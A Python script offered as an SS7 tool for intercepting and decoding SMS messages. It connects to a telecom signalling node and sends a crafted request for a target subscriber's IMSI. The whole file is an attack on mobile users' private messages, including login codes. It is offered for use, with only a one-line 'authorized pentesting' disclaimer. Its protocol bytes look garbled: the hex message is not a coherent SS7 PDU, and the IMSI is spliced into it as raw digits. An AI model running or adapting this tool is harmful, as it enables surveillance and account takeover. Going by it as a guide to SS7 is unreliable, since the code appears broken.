#!/usr/bin/env python3
"""
SS7 SMS Interception + GSM 03.40 Decoder
Author: Loay AbdelRazek (@sigploit)
License: MIT
Usage: For authorized pentesting only.
"""

import socket
import struct
from scapy.all import *
from scapy.layers.sctp import *
from scapy.contrib.sigtran import *
from gsm0338 import decode as gsm_decode  # Install: pip install gsm0338

class SS7Interception:
    def __init__(self, target_ip, target_port=2905):
        self.target_ip = target_ip
        self.target_port = target_port
        self.sctp_socket = None

    def connect_to_ss7(self):
        """Establish SCTP connection to SS7 network."""
        try:
            self.sctp_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_SCTP)
            self.sctp_socket.connect((self.target_ip, self.target_port))
            print(f"[+] Connected to SS7 node at {self.target_ip}:{self.target_port}")
        except Exception as e:
            print(f"[!] Connection failed: {e}")
            return False
        return True

    def decode_gsm_sms(self, tpdu):
        """
        Decode GSM 03.40 TPDU (SMS payload).
        Args:
            tpdu (bytes): Raw TPDU from MAP ForwardSM.
        Returns:
            str: Decoded SMS content.
        """
        try:
            # Skip User Data Header (UDH) if present
            udh_len = tpdu[0] if tpdu[0] <= 5 else 0
            sms_body = tpdu[1 + udh_len:]
            return gsm_decode(sms_body)
        except Exception as e:
            return f"[!] Decoding failed: {e}"

    def intercept_sms(self, imsi):
        """
        Intercept and decode SMS messages for a target IMSI.
        Args:
            imsi (str): Target subscriber's IMSI (e.g., "123456789012345").
        """
        if not self.connect_to_ss7():
            return

        # Craft MAP ForwardSM (GSM 03.40 SMS interception)
        map_pdu = """
            02 01 01 00 04 02 01 00 06 07 00 11 86 05 01 01 01 a0 1a 02 01 00 02 01 00 30 12 02 01 00 06 07 04 00 00 01 00 01 01 a0 06 80 04 91 {imsi}
        """.replace("\n", "").replace(" ", "").format(imsi=imsi)

        try:
            self.sctp_socket.send(bytes.fromhex(map_pdu))
            print(f"[+] Sent SMS interception request for IMSI: {imsi}")
            
            # Listen for responses
            while True:
                data = self.sctp_socket.recv(1024)
                if data:
                    decoded_sms = self.decode_gsm_sms(data)
                    print(f"[*] Intercepted SMS (Raw): {data.hex()}")
                    print(f"[*] Decoded SMS: {decoded_sms}")
        except Exception as e:
            print(f"[!] Interception error: {e}")
        finally:
            self.sctp_socket.close()

if __name__ == "__main__":
    interceptor = SS7Interception("127.0.0.1")  # Replace with live SS7 IP
    interceptor.intercept_sms("123456789012345")  # Replace with target IMSI
